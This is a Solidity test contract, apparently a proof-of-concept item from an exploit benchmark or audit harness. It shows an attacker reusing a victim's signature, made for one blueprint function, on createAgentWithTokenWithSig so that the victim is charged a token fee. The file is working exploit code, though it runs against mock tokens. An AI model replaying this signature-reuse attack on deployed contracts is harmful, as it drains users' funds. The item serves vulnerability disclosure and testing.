// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        uint256 cost = 100e18;
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        address token = address(mockToken);

        // Setup: add payment address and cost
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, cost);

        // Fund Alice and approve blueprint
        mockToken.mint(alice, cost * 2);
        vm.prank(alice);
        mockToken.approve(address(blueprint), cost * 2);

        // Alice signs deployment digest (as if for createProjectIDAndDeploymentRequestWithSig)
        (bytes memory sig, ) = generateSignature(projectId, base64Proposal, serverURL);

        // Register before funds move
        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(token);
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 aliceBefore = mockToken.balanceOf(alice);
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        // Attacker uses the signature on createAgentWithTokenWithSig
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            token,
            sig
        );

        uint256 aliceAfter = mockToken.balanceOf(alice);
        uint256 feeAfter = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        assertEq(aliceBefore - aliceAfter, cost, "Alice should be charged");
        assertEq(feeAfter - feeBefore, cost, "Fee wallet should receive cost");
    }
}
